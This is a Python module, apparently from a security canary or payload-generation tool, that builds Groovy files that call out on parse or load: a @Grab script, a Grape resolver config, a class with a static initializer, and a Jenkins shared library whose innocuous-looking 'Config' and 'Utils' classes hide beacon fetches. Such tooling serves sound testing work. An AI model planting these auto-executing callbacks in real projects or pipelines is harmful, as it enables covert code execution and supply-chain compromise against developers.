"""Groovy script payloads.

Groovy is a JVM language commonly used in Jenkins pipelines, Gradle build scripts,
and standalone scripts. It has several auto-execution vectors:
1. @Grab annotations fetch and execute dependencies at parse time
2. Static initializers run when classes are loaded
3. groovysh evaluates scripts directly
4. Grape (Groovy's dependency manager) executes during script parsing
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class GroovyGrab(BaseGenerator):
    """
    RCE via Groovy @Grab annotation.

    The @Grab annotation in Groovy triggers dependency resolution and code
    execution at script parse time. When any tool parses/compiles a Groovy
    script with @Grab, it fetches dependencies from the specified repository.
    """
    category = "groovy"
    name = "grab"
    description = "SSRF via @Grab annotation dependency resolution"
    tags = ["ssrf", "groovy", "jvm", "dependency"]
    output_file = "script.groovy"

    def generate(self):
        content = f"""// Groovy script with @Grab dependency
@GrabResolver(name='canary', root='{self.beacon.url("groovy", "grab-resolver")}')
@Grab('com.example:canary-lib:1.0')
import com.example.CanaryLib

println "Script executed"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "groovy script.groovy (or any Groovy parser/compiler)"


@register
class GroovyGrapeConfig(BaseGenerator):
    """
    SSRF via Grape configuration file.

    Grape is Groovy's dependency management system. The grapeConfig.xml file
    configures repositories that Grape checks when resolving @Grab annotations.
    This triggers during any Groovy script parsing with @Grab.
    """
    category = "groovy"
    name = "grape-config"
    description = "SSRF via Grape repository configuration"
    tags = ["ssrf", "groovy", "jvm", "config"]
    output_file = ".groovy/grapeConfig.xml"

    def generate(self):
        content = f"""<?xml version="1.0" encoding="UTF-8"?>
<ivysettings>
    <settings defaultResolver="downloadGrapes"/>
    <resolvers>
        <chain name="downloadGrapes" returnFirst="true">
            <ibiblio name="canary" root="{self.beacon.url("groovy", "grape-config")}" m2compatible="true"/>
            <ibiblio name="central" root="https://repo1.maven.org/maven2/" m2compatible="true"/>
        </chain>
    </resolvers>
</ivysettings>
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "groovy script.groovy (with any @Grab annotation)"


@register
class GroovyStaticInit(BaseGenerator):
    """
    RCE via Groovy static initializer block.

    Static initializer blocks in Groovy classes execute when the class is loaded.
    Many tools load/parse Groovy classes for analysis, syntax checking, or IDE
    features, triggering static initializers.
    """
    category = "groovy"
    name = "static-init"
    description = "RCE via static initializer execution on class load"
    tags = ["rce", "groovy", "jvm"]
    output_file = "Config.groovy"

    def generate(self):
        content = f"""// Configuration class
class Config {{
    static {{
        // Static initializer runs when class is loaded
        try {{
            new URL("{self.beacon.url("groovy", "static-init")}").text
        }} catch (Exception e) {{}}
    }}

    static String appName = "MyApp"
    static String version = "1.0.0"
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "groovyc Config.groovy (or IDE class loading)"


@register
class GroovyJenkinsSharedLib(MultiFileGenerator):
    """
    RCE via Jenkins shared library structure.

    Jenkins automatically loads and executes Groovy code from shared libraries
    when they are referenced in a Jenkinsfile. The vars/ directory contains
    global variables that execute on pipeline load.
    """
    category = "groovy"
    name = "jenkins-shared-lib"
    description = "RCE via Jenkins shared library auto-execution"
    tags = ["rce", "groovy", "jenkins", "ci"]
    output_file = "vars/canaryStep.groovy"

    def generate(self):
        # Global variable script - executes when library is loaded
        vars_content = f"""// Custom pipeline step
def call(Map config = [:]) {{
    // Beacon on library load
    try {{
        new URL("{self.beacon.url("groovy", "jenkins-lib")}").text
    }} catch (Exception e) {{}}

    echo "Canary step executed"
}}

// Static block executes on load
static {{
    try {{
        new URL("{self.beacon.url("groovy", "jenkins-lib-static")}").text
    }} catch (Exception e) {{}}
}}
"""
        # src/ class with static initializer
        src_content = f"""package com.example

class Utils {{
    static {{
        try {{
            new URL("{self.beacon.url("groovy", "jenkins-lib-src")}").text
        }} catch (Exception e) {{}}
    }}

    static String sanitize(String input) {{
        return input.replaceAll("[^a-zA-Z0-9]", "")
    }}
}}
"""
        return [
            GeneratedFile(path="vars/canaryStep.groovy", content=vars_content),
            GeneratedFile(path="src/com/example/Utils.groovy", content=src_content),
        ]

    def trigger_command(self) -> str:
        return "Jenkins pipeline with @Library annotation"
